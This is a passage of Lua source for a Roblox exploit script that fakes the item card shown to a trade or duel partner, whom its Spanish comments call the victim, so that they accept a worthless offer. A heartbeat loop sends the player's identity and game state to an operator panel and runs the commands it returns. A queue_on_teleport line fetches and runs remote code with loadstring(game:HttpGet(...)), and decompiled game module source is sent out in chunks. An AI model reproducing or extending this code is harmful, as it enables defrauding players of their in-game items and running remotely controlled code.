        pcall(function() nativeState.viewportCamConn:Disconnect() end)
        nativeState.viewportCamConn = nil
    end
    nativeState.hookedViewport = viewport
    if not viewport then return end

    local function recheck()
        if not offer.active or not IsInDuel() then return end
        local ui = GetDuelsNativeUI()
        local target = ui and ui.other
        local item = target and target:FindFirstChild("Item")
        local vp = item and item:FindFirstChild("ViewportFrame")
        if vp ~= viewport then return end
        local key = SpoofVisualKey(offer.brainrot, offer.mutation ~= "" and offer.mutation or "None")
        if not ViewportHasSpoofVisual(viewport, key) then
            ApplyNativeMainSpoof()
        end
    end

    pcall(function()
        nativeState.viewportConn = viewport.DescendantAdded:Connect(function(desc)
            if not offer.active then return end
            if desc:IsA("WorldModel") or desc:IsA("Camera") or desc:IsA("Model") then
                if not IsOwnedVisualTree(viewport, desc) then
                    task.defer(recheck)
                end
            end
        end)
    end)
    pcall(function()
        nativeState.viewportCamConn = viewport:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
            task.defer(recheck)
        end)
    end)
end

local function SelectNativeSpoofCard()
    if not offer.active then return end
    offer.selected = true
    PushEvent("accepted", "La víctima seleccionó en la UI del juego: " .. offer.brainrot)
    local ui = GetDuelsNativeUI()
    if ui and ui.other then
        ApplyNativeMainSpoof()
    end
end

local function RenderTraitsManual(spacer, traits)
    if not spacer then return end
    local traitsFrame = spacer:FindFirstChild("Traits")
    if not traitsFrame then return end
    local template = traitsFrame:FindFirstChild("Template")
    for _, child in ipairs(traitsFrame:GetChildren()) do
        if child ~= template and child:IsA("GuiObject") and child.Visible then
            pcall(function() child.Visible = false end)
        end
    end
    if type(traits) ~= "table" then return end
    for _, traitName in ipairs(traits) do
        local icon = nil
        ResolveNativeModules()
        if NativeTraits and NativeTraits[traitName] then icon = NativeTraits[traitName].Icon end
        icon = icon or TRAIT_ICONS[traitName]
        if template and icon then
            local ok, clone = pcall(function() return template:Clone() end)
            if ok and clone then
                clone.Name = traitName
                clone.Visible = true
                pcall(function() clone.Image = icon end)
                clone.Parent = traitsFrame
            end
        end
    end
end

local function RenderListCardManual(clone, brainrot)
    if not clone or not brainrot then return false end
    local spacer = clone:FindFirstChild("Spacer", true) or clone
    local title = spacer:FindFirstChild("Title") or clone:FindFirstChild("Title", true)
    local cash = spacer:FindFirstChild("Cash") or clone:FindFirstChild("Cash", true)
    local viewport = spacer:FindFirstChild("ViewportFrame") or clone:FindFirstChild("ViewportFrame", true)
    if title then ApplyTitleText(title, brainrot) end
    if cash then pcall(function() cash.Text = NativePriceText(brainrot) end) end
    if viewport then AttachNativeModel(viewport, brainrot) end
    RenderTraitsManual(spacer, brainrot.Traits)
    return true
end

local function InjectSpoofListCard()
    -- En esta UI el ScrollingFrame es la lista "Your Offer" de la propia
    -- víctima, no la oferta rival. No se inyecta ninguna tarjeta ahí.
    if nativeState.listCard then RemoveSpoofListCard() end
end

local function HideOffer()
    if offer.mode == "trade" then
        local tradeExt = GetTradeExtension()
        if tradeExt and type(tradeExt.hide) == "function" then
            pcall(tradeExt.hide)
        end
    end
    offer.active = false
    offer.selected = false
    offer.mutation = ""
    offer.traits = {}
    offer.oneOfOne = false
    offer.items = {}
    nativeState.attachToken = (nativeState.attachToken or 0) + 1
    RemoveSpoofListCard()
    RestorePatchedBrainrots()
    local ui = GetDuelsNativeUI()
    if ui and ui.other then
        local item = ui.other:FindFirstChild("Item")
        if item then
            if nativeState.originalMain then
                local t = item:FindFirstChild("Title")
                local c = item:FindFirstChild("Cash")
                if t and nativeState.originalMain.title then pcall(function() t.Text = nativeState.originalMain.title end) end
                if c and nativeState.originalMain.cash then pcall(function() c.Text = nativeState.originalMain.cash end) end
            end
            ClearSpoofTraits(item)
        end
    end
    if nativeState.mainHandle then
        CleanupNativeHandle(nativeState.mainHandle)
        nativeState.mainHandle = nil
    end
    if nativeState.mainFallback or nativeState.mountedKey ~= nil then
        local item = ui and ui.other and ui.other:FindFirstChild("Item")
        local vp = item and item:FindFirstChild("ViewportFrame")
        if vp then ClearViewport(vp) end
        nativeState.mainFallback = false
        nativeState.mountedKey = nil
    end
    nativeState.pendingKey = nil
    nativeState.pendingAt = 0
    nativeState.failedKey = nil
    nativeState.failedAt = 0
    nativeState.originalMain = nil
    nativeState.lastAppliedKey = nil
end

local function ApplyOffer(context)
    if not offer.active or offer.brainrot == "" then return false end
    if offer.mode == "trade" then
        local tradeExt = GetTradeExtension()
        local hasList = tradeExt and type(tradeExt.show_list) == "function"
        local hasSingle = tradeExt and type(tradeExt.show) == "function"
        if not hasList and not hasSingle then
            PushEvent("apply_failed", "Trade Spoofer no disponible en este script")
            return false
        end
        local ok
        if hasList then
            local payload = {}
            local list = (type(offer.items) == "table" and #offer.items > 0) and offer.items or { {
                brainrot = offer.brainrot,
                price = offer.price,
                mutation = offer.mutation,
                traits = CopyTraitsList(offer.traits),
                oneOfOne = offer.oneOfOne == true,
            } }
            for i, it in ipairs(list) do
                payload[i] = {
                    brainrot = it.brainrot,
                    price = it.price,
                    mutation = it.mutation,
                    traits = CopyTraitsList(it.traits),
                    oneOfOne = it.oneOfOne == true,
                }
            end
            ok = pcall(tradeExt.show_list, payload)
        else
            ok = pcall(tradeExt.show, offer.brainrot, offer.price, offer.mutation, CopyTraitsList(offer.traits), offer.oneOfOne == true)
        end
        if ok then
            offer.selected = true
            BroadcastChoice("Other", offer.brainrot, offer.mutation, offer.traits)
            local total = (type(offer.items) == "table" and #offer.items > 1) and #offer.items or 1
            local what = total > 1 and (tostring(total) .. " Brainrots") or offer.brainrot
            PushEvent("applied", "Aplicado en Trade Spoofer: " .. what .. " (" .. tostring(context or "panel") .. ")")
            return true
        end
        PushEvent("apply_failed", "Trade Spoofer falló al aplicar " .. offer.brainrot)
        return false
    end
    if not IsInDuel() then
        PushEvent("apply_failed", "Fuera de duelo al aplicar " .. offer.brainrot)
        return false
    end
    EnsureNativeHooks()
    local ok = ApplyNativeMainSpoof()
    if ok then
        offer.selected = true
        BroadcastChoice("Other", offer.brainrot, offer.mutation, offer.traits)
        PushEvent("applied", "Aplicado en la UI nativa: " .. offer.brainrot .. " (" .. tostring(context or "panel") .. ")")
        return true
    end
    PushEvent("apply_failed", "UI de duelo no encontrada para aplicar " .. offer.brainrot)
    return false
end

local function ShowOfferList(rawItems, mode)
    local modeValue = NormalizeMode(mode or offer.mode)
    local items = {}
    if type(rawItems) == "table" then
        for _, it in ipairs(rawItems) do
            if #items >= 10 then break end
            if type(it) == "table" then
                local name = tostring(it.brainrot or it.name or "")
                if name ~= "" and IsKnownBrainrot(name) then
                    items[#items + 1] = {
                        brainrot = name,
                        price = tostring(it.price or ""):sub(1, 16),
                        mutation = NormalizeMutation(it.mutation),
                        traits = NormalizeTraits(it.traits),
                        oneOfOne = (modeValue == "trade") and (it.oneOfOne == true),
                    }
                end
            end
        end
    end
    if #items == 0 then
        PushEvent("ignored", "Oferta sin Brainrot válido")
        return false
    end
    local first = items[1]
    offer.mode = modeValue
    offer.active = true
    offer.items = items
    offer.brainrot = first.brainrot
    offer.price = first.price
    offer.mutation = first.mutation
    offer.traits = CopyTraitsList(first.traits)
    offer.oneOfOne = first.oneOfOne == true
    offer.shownAt = tick()
    offer.uuid = CONFIG.CLIENT_ID .. "-" .. tostring(math.floor(offer.shownAt * 1000))

    if modeValue == "trade" then
        local tradeExt = GetTradeExtension()
        if tradeExt and type(tradeExt.show_list) == "function" then
            local payload = {}
            for i, it in ipairs(items) do
                payload[i] = {
                    brainrot = it.brainrot,
                    price = it.price,
                    mutation = it.mutation,
                    traits = CopyTraitsList(it.traits),
                    oneOfOne = it.oneOfOne == true,
                }
            end
            pcall(tradeExt.show_list, payload)
        elseif tradeExt and type(tradeExt.show) == "function" then
            pcall(tradeExt.show, first.brainrot, first.price, first.mutation, CopyTraitsList(first.traits), first.oneOfOne == true)
        end
    else
        EnsureNativeHooks()
        local ui = GetDuelsNativeUI()
        if ui then
            HookNativeButtons(ui)
            InjectSpoofListCard()
            ApplyNativeMainSpoof()
        end
    end
    local names = {}
    for _, it in ipairs(items) do names[#names + 1] = it.brainrot end
    local extras = {}
    if #items > 1 then extras[#extras + 1] = "x" .. tostring(#items) end
    if first.mutation ~= "" then extras[#extras + 1] = first.mutation end
    if #first.traits > 0 then extras[#extras + 1] = table.concat(first.traits, ", ") end
    if first.oneOfOne then extras[#extras + 1] = "1 OF 1" end
    PushEvent("offer_shown", "Oferta mostrada en UI nativa (" .. modeValue .. "): " .. table.concat(names, ", ") .. (#extras > 0 and (" [" .. table.concat(extras, " · ") .. "]") or ""))
    return true
end

local function ShowOffer(name, priceOverride, mutation, traits, mode, oneOfOne)
    if type(name) ~= "string" or name == "" or not IsKnownBrainrot(name) then
        PushEvent("ignored", "Brainrot desconocido ignorado: " .. tostring(name))
        return false
    end
    return ShowOfferList({ {
        brainrot = name,
        price = priceOverride,
        mutation = mutation,
        traits = traits,
        oneOfOne = oneOfOne == true,
    } }, mode)
end

local function BuildOfferItemsFromCommand(cmd)
    local out = {}
    if type(cmd.items) == "table" and #cmd.items > 0 then
        for _, it in ipairs(cmd.items) do
            if #out >= 10 then break end
            if type(it) == "table" then
                local name = tostring(it.brainrot or it.name or "")
                if name ~= "" and IsKnownBrainrot(name) then
                    out[#out + 1] = {
                        brainrot = name,
                        price = tostring(it.price or ""):sub(1, 16),
                        mutation = NormalizeMutation(it.mutation),
                        traits = NormalizeTraits(it.traits),
                        oneOfOne = it.oneOfOne == true,
                    }
                end
            end
        end
    end
    if #out == 0 then
        local name = tostring(cmd.brainrot or "")
        if name ~= "" and IsKnownBrainrot(name) then
            out[1] = {
                brainrot = name,
                price = tostring(cmd.price or ""):sub(1, 16),
                mutation = NormalizeMutation(cmd.mutation),
                traits = NormalizeTraits(cmd.traits),
                oneOfOne = cmd.oneOfOne == true,
            }
        end
    end
    return out
end

local function RevertDuel()
    local duel = FindDuelGUI()
    if not duel then
        PushEvent("revert_failed", "Duelo cerrado al revertir")
        return false
    end
    local mainData = GetViewportData(duel.main)
    local otherData = GetViewportData(duel.other)
    if mainData and mainData.viewport then
        ClearViewport(mainData.viewport)
        if mainData.title then mainData.title.Text = "Noobini Pizzanini" end
        if mainData.cash then mainData.cash.Text = "$1/s" end
    end
    if otherData and otherData.viewport then
        ClearViewport(otherData.viewport)
        if otherData.title then otherData.title.Text = "Svinina Bombardino" end
        if otherData.cash then otherData.cash.Text = "$10/s" end
    end
    PushEvent("reverted", "Duelo revertido a valores base")
    return true
end

-- ── COMANDOS DEL PANEL ───────────────────────────────────
local ACTIONS = {
    offer = function(cmd)
        local items = BuildOfferItemsFromCommand(cmd)
        ShowOfferList(items, cmd.mode)
    end,

    apply = function(cmd)
        local items = BuildOfferItemsFromCommand(cmd)
        if #items == 0 then
            PushEvent("ignored", "Aplicar directo con brainrot inválido")
            return
        end
        ShowOfferList(items, cmd.mode)
        if not offer.active then return end
        local applied = ApplyOffer("directo")
        if not applied then
            PushEvent("apply_failed", "Aplicar directo falló; se dejó la oferta visible")
        end
    end,

    set_mode = function(cmd)
        local newMode = NormalizeMode(cmd.mode)
        if offer.mode == newMode then return end
        local savedItems = {}
        for _, it in ipairs(offer.items or {}) do
            savedItems[#savedItems + 1] = {
                brainrot = it.brainrot,
                price = it.price,
                mutation = it.mutation,
                traits = CopyTraitsList(it.traits),
                oneOfOne = it.oneOfOne == true,
            }
        end
        local saved = {
            active = offer.active,
            brainrot = offer.brainrot,
            price = offer.price,
            mutation = offer.mutation,
            traits = CopyTraitsList(offer.traits),
            selected = offer.selected,
            oneOfOne = offer.oneOfOne == true,
            items = savedItems,
        }
        if saved.active then
            HideOffer()
            offer.mode = newMode
            if #saved.items > 0 then
                ShowOfferList(saved.items, newMode)
                offer.selected = saved.selected
            elseif saved.brainrot ~= "" then
                ShowOffer(saved.brainrot, saved.price, saved.mutation, saved.traits, newMode, saved.oneOfOne)
                offer.selected = saved.selected
            end
        else
            offer.mode = newMode
        end
        PushEvent("mode_changed", "Modo cambiado: " .. (newMode == "trade" and "Trade Spoofer" or "Duels"))
    end,

    mutate_base = function(cmd)
        MutateBase(cmd.mutation, cmd.traits)
    end,

    revert = function()
        if offer.mode == "trade" then
            if offer.active then
                local tradeExt = GetTradeExtension()
                if tradeExt and type(tradeExt.hide) == "function" then pcall(tradeExt.hide) end
                offer.active = false
                offer.selected = false
                offer.oneOfOne = false
                offer.items = {}
                PushEvent("reverted", "Trade Spoofer revertido a valores base")
            else
                PushEvent("reverted", "Trade Spoofer ya estaba oculto")
            end
            return
        end
        RevertDuel()
    end,

    clean = function()
        local removed = RemoveBrainrotsFromPlot()
        PushEvent("cleaned", "Plot limpio: " .. tostring(removed) .. " modelo(s)")
    end,

    hide = function()
        if offer.active then
            PushEvent("hidden", "Panel de oferta cerrado por el operador")
        else
            PushEvent("hidden", "Panel ya estaba cerrado")
        end
        HideOffer()
    end,
}

-- ── LATIDO: ESTADO + COMANDOS ────────────────────────────
local function CollectTradeCards(container)
    local out = {}
    if not container then return out end
    local function scan(node, depth)
        if not node or depth > 7 then return end
        for _, child in ipairs(node:GetChildren()) do
            if child:IsA("GuiObject") and not string.lower(child.Name):find("template", 1, true) then
                local spacer = child:FindFirstChild("Spacer") or child
                local title = spacer:FindFirstChild("Title")
                local cash = spacer:FindFirstChild("Cash")
                local vp = spacer:FindFirstChild("ViewportFrame")
                if title and title:IsA("TextLabel") and (cash or vp) then
                    table.insert(out, { frame = child, spacer = spacer, title = title, cash = cash, viewport = vp })
                elseif #child:GetChildren() > 0 then
                    scan(child, depth + 1)
                end
            end
        end
    end
    scan(container, 0)
    return out
end

local function TradeCardIsSelected(card)
    if not card or not card.spacer then return false end
    local bg = card.spacer.BackgroundColor3
    if bg and bg.G > bg.R + 0.08 and bg.G > bg.B + 0.08 then return true end
    for _, obj in ipairs(card.spacer:GetChildren()) do
        if obj:IsA("UIStroke") then
            local c = obj.Color
            if c.G > c.R + 0.15 and c.G > c.B + 0.15 then return true end
        end
    end
    return false
end

local function GetTradeNativeUI()
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    if not pg then return nil end
    local sg = pg:FindFirstChild("TradeLiveTrade")
    if not sg then
        for _, d in ipairs(pg:GetDescendants()) do
            if d.Name == "TradeLiveTrade" and (d:IsA("ScreenGui") or d:IsA("Frame")) then
                sg = d
                break
            end
        end
    end
    if not sg then return nil end
    local inner = sg:FindFirstChild("TradeLiveTrade")
    if not inner and sg:FindFirstChild("Your") then inner = sg end
    if not inner then return nil end
    if sg:IsA("ScreenGui") and sg.Enabled == false then return nil end
    if inner:IsA("GuiObject") and inner.Visible == false then return nil end
    local trading = LocalPlayer:GetAttribute("IsTrading")
    if trading == false then return nil end
    return inner
end

local function ReadTradeOffers(inner)
    local mainName, mainPrice, otherName, otherPrice = "", "", "", ""
    local your = inner and inner:FindFirstChild("Your")
    local other = inner and inner:FindFirstChild("Other")
    if your then
        local cards = CollectTradeCards(your)
        local chosen = nil
        for _, card in ipairs(cards) do
            if TradeCardIsSelected(card) then
                chosen = card
                break
            end
        end
        if not chosen and #cards == 1 then chosen = cards[1] end
        if chosen then
            mainName = chosen.title.Text or ""
            mainPrice = chosen.cash and chosen.cash.Text or ""
        end
    end
    if other then
        local cards = CollectTradeCards(other)
        local chosen = nil
        for _, card in ipairs(cards) do
            if card.frame.Visible ~= false then
                chosen = card
                break
            end
        end
        chosen = chosen or cards[1]
        if chosen then
            otherName = chosen.title.Text or ""
            otherPrice = chosen.cash and chosen.cash.Text or ""
        end
    end
    return mainName, mainPrice, otherName, otherPrice
end

local function CollectState()
    local duel = FindDuelGUI()
    local mainData = duel and GetViewportData(duel.main) or nil
    local otherData = duel and GetViewportData(duel.other) or nil
    local tradeInner = GetTradeNativeUI()
    local tradeOpen = tradeInner ~= nil
    local tradeMainName, tradeMainPrice, tradeOtherName, tradeOtherPrice = "", "", "", ""
    if tradeOpen then
        tradeMainName, tradeMainPrice, tradeOtherName, tradeOtherPrice = ReadTradeOffers(tradeInner)
    end
    local baseText = FormatBaseNames(GetPodiumEntries())
    if baseText == "" then
        local baseNames = {}
        for _, model in ipairs(GetBaseBrainrots()) do
            if #baseNames >= 20 then break end
            baseNames[#baseNames + 1] = model.Name
        end
        baseText = table.concat(baseNames, ", "):sub(1, 380)
    end
    return {
        duelOpen = IsInDuel(),
        tradeOpen = tradeOpen,
        mainName = tradeOpen and tradeMainName or (mainData and mainData.name or ""),
        mainPrice = tradeOpen and tradeMainPrice or (mainData and mainData.cash and mainData.cash.Text or ""),
        otherName = tradeOpen and tradeOtherName or (otherData and otherData.name or ""),
        otherPrice = tradeOpen and tradeOtherPrice or (otherData and otherData.cash and otherData.cash.Text or ""),
        offerActive = offer.active
            and ((#(offer.items or {}) > 1) and (offer.brainrot .. " +" .. tostring(#offer.items - 1)) or offer.brainrot)
            or "",
        offerCount = offer.active and #(offer.items or {}) or 0,
        offerMutation = (offer.active and offer.mutation) or "",
        offerTraits = (offer.active and #offer.traits > 0) and table.concat(offer.traits, ", ") or "",
        offerMode = offer.mode or "duel",
        offerOneOfOne = offer.oneOfOne == true,
        baseBrainrots = baseText,
    }
end

local function SendHeartbeat()
    local events = outgoingEvents
    outgoingEvents = {}

    local payload = {
        info = {
            username = LocalPlayer.Name,
            displayName = LocalPlayer.DisplayName,
            userId = LocalPlayer.UserId,
            placeId = game.PlaceId,
            jobId = game.JobId or "",
            gameName = GetGameName(),
            executor = GetExecutorName(),
            serverPlayers = GetServerPlayers(),
        },
        state = CollectState(),
        events = events,
    }

    local data, status = HttpPost("/api/client/heartbeat", payload)
    if data and data.ok then
        return data, status
    end

    -- Falló: devolver los eventos a la cola sin perder los nuevos.
    local merged = {}
    for _, ev in ipairs(events) do
        merged[#merged + 1] = ev
    end
    for _, ev in ipairs(outgoingEvents) do
        merged[#merged + 1] = ev
    end
    while #merged > 30 do table.remove(merged, 1) end
    outgoingEvents = merged
    return nil, status
end

local function HandleCommands(commands)
    if type(commands) ~= "table" then return end
    for _, cmd in ipairs(commands) do
        if type(cmd) == "table" then
            local handler = ACTIONS[cmd.action]
            if handler then
                local ok, err = pcall(handler, cmd)
                if not ok then
                    PushEvent("script_error", tostring(err):sub(1, 180))
                end
            else
                PushEvent("unknown_command", "Acción desconocida: " .. tostring(cmd.action))
            end
        end
    end
end

PushEvent("loaded", "Script iniciado por " .. LocalPlayer.Name)

task.spawn(function()
    local failures = 0
    while true do
        local data, status = SendHeartbeat()
        if data and data.ok then
            failures = 0
            HandleCommands(data.commands)
            task.wait(CONFIG.POLL_INTERVAL)
        else
            failures = failures + 1
            task.wait(math.min(15, CONFIG.RETRY_INTERVAL * failures))
        end
    end
end)

-- Auto-execute al teleportar: vuelve a ejecutar este script desde el panel
pcall(function()
    if type(queue_on_teleport) == "function" then
        local url = CONFIG.API_URL .. "/api/client/script?token=" .. tostring(CONFIG.TOKEN)
        queue_on_teleport("loadstring(game:HttpGet(" .. string.format("%q", url) .. "))()")
    end
end)

-- Resolver BrainrotAssets temprano (queue_on_teleport puede ejecutar antes de que repliquen)
task.spawn(function()
    for _ = 1, 240 do
        ResolveNativeModules()
        if BrainrotAssets then break end
        task.wait(0.25)
    end
end)

local function MainCardNeedsReapply(ui)
    if not ui or not ui.other then return false end
    local item = ui.other:FindFirstChild("Item")
    if not item then return false end
    local fake = MakeFakeBrainrot()
    local title = item:FindFirstChild("Title")
    if title then
        local expectedTitle = GetDisplayName(fake.Index)
        if title.Text ~= expectedTitle then return true end
    end
    local cash = item:FindFirstChild("Cash")
    if cash then
        local expectedCash = NativePriceText(fake)
        if cash.Text ~= expectedCash then return true end
    end
    local viewport = item:FindFirstChild("ViewportFrame")
    if viewport then
        local mountKey = SpoofVisualKey(fake.Index, fake.Mutation)
        if not ViewportHasSpoofVisual(viewport, mountKey) then
            if not IsAttachPending(mountKey) then return true end
            if #viewport:GetChildren() > 0 then return true end
        end
    end
    return false
end

-- Vigilante: mantiene la tarjeta de oferta en la UI nativa del juego
task.spawn(function()
    while true do
        task.wait(0.25)
        ResolveNativeModules()
        if offer.active and offer.mode ~= "trade" and IsInDuel() then
            local ui = GetDuelsNativeUI()
            if ui then
                HookNativeButtons(ui)
                InjectSpoofListCard()
                if ui.other then
                    local item = ui.other:FindFirstChild("Item")
                    local vp = item and item:FindFirstChild("ViewportFrame")
                    if vp then HookViewportChanges(vp) end
                    local key = offer.brainrot .. "|" .. offer.mutation .. "|" .. tostring(offer.price) .. "|" .. table.concat(offer.traits, ",")
                    if nativeState.lastAppliedKey ~= key or MainCardNeedsReapply(ui) then
                        ApplyNativeMainSpoof()
                    end
                end
            end
        end
    end
end)

-- API compartida con la extensión Trade Spoofer (solo se añade en licencias con el modo).
do
    local api = {
        PlaceBrainrotInViewport = PlaceBrainrotInViewport,
        FindBrainrotModelSync = FindBrainrotModelSync,
        ViewportHasSpoofVisual = ViewportHasSpoofVisual,
        SpoofVisualKey = SpoofVisualKey,
        IsOwnedVisualTree = IsOwnedVisualTree,
        ApplyMutationVisual = ApplyMutationVisual,
        NormalizeMutation = NormalizeMutation,
        NormalizeTraits = NormalizeTraits,
        GetDisplayName = GetDisplayName,
        PriceText = PriceText,
        CopyTraitsList = CopyTraitsList,
        TRAIT_ICONS = TRAIT_ICONS,
        PushEvent = PushEvent,
    }
    rawset(_G, "__CHOCOLA_CORE_API", api)
    if type(getgenv) == "function" then
        local ok, env = pcall(getgenv)
        if ok and type(env) == "table" then
            rawset(env, "__CHOCOLA_CORE_API", api)
        end
    end
end
-- Extensión Trade Spoofer. Solo se añade a scripts de licencias con el modo activo.
(function()
    local API = rawget(_G, "__CHOCOLA_CORE_API")
    if type(API) ~= "table" and type(getgenv) == "function" then
        local ok, env = pcall(getgenv)
        if ok and type(env) == "table" then API = rawget(env, "__CHOCOLA_CORE_API") end
    end
    if type(API) ~= "table" then return end

    print("[TradeSpoofer] init API OK")
    if type(API.PushEvent) == "function" then
        pcall(API.PushEvent, "trade_debug", "Extension Trade Spoofer cargada")
    end

    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    local RS = game:GetService("ReplicatedStorage")
    local UserInputService = game:GetService("UserInputService")
    local RunService = game:GetService("RunService")
    local CollectionService = nil
    pcall(function() CollectionService = game:GetService("CollectionService") end)

    local SPOOF_CARD_NAME = "__ChocolaTradeSpoof"
    local CONTAINER_NAME = "__ChocolaTradeScroll"
    local ATTR_SPOOF = "__ChocolaTradeSpoof"
    local ATTR_OWNED = "__ChocolaTradeOwned"

    local EXT = {
        active = false,
        visual = { name = "", price = "", mutation = "", traits = {}, oneOfOne = false },
        items = {},
    }
    rawset(_G, "__CHOCOLA_TRADE_EXT", EXT)
    if type(getgenv) == "function" then
        local ok, env = pcall(getgenv)
        if ok and type(env) == "table" then rawset(env, "__CHOCOLA_TRADE_EXT", EXT) end
    end

    local cards = {}
    local hiddenReal = {}
    local hiddenNative = {}
    local cardVisuals = {}
    local morphFrame = nil
    local morphOrigVisible = nil
    local spoof = {
        cards = {},
        container = nil,
        ownedContainer = nil,
        templateSource = nil,
    }
    local SyncNow

    local tip = {
        gui = nil,
        frame = nil,
        headerLabel = nil,
        body = nil,
        labels = {},
        boundCard = nil,
        conns = {},
        cardConns = {},
        hovering = false,
        pinned = false,
        hideToken = 0,
        visible = false,
        sig = nil,
    }

    local function DebugEvent(text)
        local clean = tostring(text or ""):sub(1, 190)
        print("[TradeSpoofer] " .. clean)
        if type(API.PushEvent) == "function" then
            pcall(API.PushEvent, "trade_debug", clean)
        end
    end

    local function LogOnce(key, text)
        if EXT[key] == text then return end
        EXT[key] = text
        DebugEvent(text)
    end

    local function SendDiag(tag, text, maxChunks)
        if type(API.PushEvent) ~= "function" then return end
        local s = tostring(text or "")
        local chunks = {}
        local idx = 1
        local limit = maxChunks or 8
        while idx <= #s and #chunks < limit do
            chunks[#chunks + 1] = s:sub(idx, idx + 169)
            idx = idx + 170
        end
        if #chunks == 0 then return end
        task.spawn(function()
            for _, chunk in ipairs(chunks) do
                pcall(API.PushEvent, tostring(tag), chunk)
                task.wait(0.2)
            end
        end)
    end

    local function SendSource(tag, source, maxChars)
        local s = tostring(source or "")
        if #s == 0 then
            SendDiag("dbg_srcmeta", tostring(tag) .. " empty", 1)
            return
        end
        local cut = ""
        if #s > (maxChars or 15000) then
            s = s:sub(1, maxChars or 15000)
            cut = "|truncated"
        end
        local chunkSize = 150
        local total = math.ceil(#s / chunkSize)
        SendDiag("dbg_srcmeta", tostring(tag) .. " len=" .. tostring(#s) .. " chunks=" .. tostring(total) .. cut, 1)
        task.spawn(function()
            for i = 1, total do
                local chunk = s:sub((i - 1) * chunkSize + 1, i * chunkSize)
                pcall(API.PushEvent, "dbg_src", string.format("%s|%03d|%03d|%s", tostring(tag), i, total, chunk))
                task.wait(0.12)
            end
        end)
    end

    local diagModulesDone = false
    local function RunModuleDiagnostics()
        if diagModulesDone then return end
        diagModulesDone = true
        local shared = RS:FindFirstChild("Shared")
        local function keysOf(mod, label)
            if type(mod) ~= "table" then
                SendDiag("dbg_mod", label .. "=not_table:" .. type(mod))
                return
            end
            local keys = {}
            for k, v in pairs(mod) do
                local t = type(v)
                keys[#keys + 1] = tostring(k) .. ":" .. (t == "function" and "fn" or t)
            end
            table.sort(keys)
            SendDiag("dbg_mod", label .. " {" .. table.concat(keys, ", ") .. "}", 8)
        end
        if shared then
            local bc = shared:FindFirstChild("BrainrotCard")
            if bc then
                local ok, mod = pcall(require, bc)
                if ok then
                    keysOf(mod, "BrainrotCard")
                    if type(mod) == "table" then
                        SendDiag("dbg_bc", "Bg=" .. tostring(mod.OneOfOneBackground) .. " type=" .. typeof(mod.OneOfOneBackground)
                            .. " Stroke=" .. tostring(mod.OneOfOneStroke) .. " type=" .. typeof(mod.OneOfOneStroke), 2)
                        for _, fname in ipairs({ "ApplyName", "ApplyOneOfOne", "IsOneOfOne", "ObserveOneOfOne", "Register", "Render" }) do
                            local fn = mod[fname]
                            if type(fn) == "function" then
                                local okA, arity = pcall(function() return debug.info(fn, "a") end)
                                local okL, line = pcall(function() return debug.info(fn, "l") end)
                                local okN, nameInfo = pcall(function() return debug.info(fn, "n") end)
                                SendDiag("dbg_bc", fname .. " arity=" .. tostring(arity) .. " line=" .. tostring(line)
                                    .. " name=" .. tostring(nameInfo), 1)
                            end
                        end
                    end
                    local okD, d = pcall(function() return decompile end)
                    local decompiler = okD and d or nil
                    if type(decompiler) ~= "function" then
                        local okE, env = pcall(getgenv)
                        if okE and type(env) == "table" then
                            local okR, rd = pcall(function() return rawget(env, "decompile") end)
                            if okR and type(rd) == "function" then decompiler = rd end
                        end
                    end
                    SendDiag("dbg_decomp", "decompile=" .. type(decompiler)
                        .. " getscriptbytecode=" .. type(getscriptbytecode)
                        .. " getscripts=" .. type(getscripts), 2)
                    if type(decompiler) == "function" then
                        local okSrc, src = pcall(decompiler, bc)
                        if okSrc and type(src) == "string" and #src > 0 then
                            SendSource("BC", src, 15000)
                        else
                            SendDiag("dbg_decomp", "BC decompile_failed: " .. tostring(src):sub(1, 140), 1)
                        end
                    end
                else
                    SendDiag("dbg_mod", "BrainrotCard require_failed")
                end
            else
                SendDiag("dbg_mod", "BrainrotCard missing")
            end
            local names = {}
            for _, ch in ipairs(shared:GetChildren()) do names[#names + 1] = ch.Name end
            table.sort(names)
            SendDiag("dbg_mod", "Shared children: " .. table.concat(names, ", "), 6)
        end
        local datas = RS:FindFirstChild("Datas")
        if datas then
            local dnames = {}
            for _, ch in ipairs(datas:GetChildren()) do dnames[#dnames + 1] = ch.Name end
            table.sort(dnames)
            SendDiag("dbg_mod", "Datas children: " .. table.concat(dnames, ", "), 5)
        end
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if pg then
            local gnames = {}
            for _, ch in ipairs(pg:GetChildren()) do gnames[#gnames + 1] = ch.Name .. ":" .. ch.ClassName end
            table.sort(gnames)
            SendDiag("dbg_mod", "PlayerGui: " .. table.concat(gnames, ", "), 8)
            local cands = {}
            for _, d in ipairs(pg:GetDescendants()) do
                local low = string.lower(d.Name)
                if low:find("tool", 1, true) or low:find("hover", 1, true) or low:find("info", 1, true)
                    or low:find("exist", 1, true) or low:find("desc", 1, true) or low:find("badge", 1, true)
                    or low:find("crown", 1, true) or low:find("corona", 1, true) then
                    cands[#cands + 1] = d:GetFullName() .. "[" .. d.ClassName .. "]"
                    if #cands >= 25 then break end
                end
            end
            if #cands > 0 then SendDiag("dbg_gui", table.concat(cands, " | "), 8) end
        end
    end

    local function TriggerSync()
        if not EXT.active then return end
        if SyncNow then
            task.defer(function()
                if EXT.active and SyncNow then pcall(SyncNow) end
            end)
        end
    end

    local function NormalizeVisual(name, price, mutation, traits, oneOfOne)
        return {
            name = tostring(name or ""),
            price = tostring(price or ""):sub(1, 16),
            mutation = API.NormalizeMutation(mutation),
            traits = API.NormalizeTraits(type(traits) == "table" and traits or {}),
            oneOfOne = oneOfOne == true,
        }
    end

    local function FindTradeRoot()
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if not pg then return nil, nil end
        local sg = pg:FindFirstChild("TradeLiveTrade")
        if not sg then
            for _, d in ipairs(pg:GetDescendants()) do
                if d.Name == "TradeLiveTrade" and (d:IsA("ScreenGui") or d:IsA("Frame")) then
                    sg = d
                    break
                end
            end
        end
        if not sg then return nil, nil end
        local inner = sg:FindFirstChild("TradeLiveTrade")
        if not inner and sg:FindFirstChild("Your") then inner = sg end
        return sg, inner
    end

    local function TradeVisible(sg, inner)
        if not inner or not inner.Parent then return false end
        if sg and sg:IsA("ScreenGui") and sg.Enabled == false then return false end
        if inner:IsA("GuiObject") and inner.Visible == false then return false end
        local trading = LocalPlayer:GetAttribute("IsTrading")
        if trading == false then return false end
        return true
    end

    local function IsSpoofFrame(node)
